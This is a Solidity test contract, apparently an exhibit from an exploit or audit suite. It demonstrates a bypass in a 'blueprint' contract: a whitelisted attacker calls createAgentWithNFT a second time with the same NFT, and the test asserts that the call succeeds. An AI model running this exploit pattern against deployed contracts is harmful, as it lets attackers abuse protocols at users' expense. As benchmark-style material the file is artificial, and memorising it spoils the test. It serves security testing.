// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L00_r1 is ExhibitHarness {
    address private attacker;
    MockERC721 private nft;

    bytes32 private constant PROJECT_ID = bytes32(uint256(0x1234));
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER_URL = "https://app.crestal.network";
    uint256 private constant TOKEN_ID = 1;

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = vm.addr(0xB0B);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();
        _firstCreate();
        _secondCreate();
    }

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, TOKEN_ID);
    }

    function _firstCreate() private {
        vm.prank(attacker);
        blueprint.createAgentWithNFT(PROJECT_ID, PROPOSAL, address(0), SERVER_URL, TOKEN_ID);
    }

    function _secondCreate() private {
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            PROJECT_ID,
            PROPOSAL,
            address(0),
            SERVER_URL,
            TOKEN_ID
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedRepeatedCreateAgentWithNFT", address(blueprint), data);
        assertTrue(ok, "second createAgentWithNFT should succeed");
    }
}
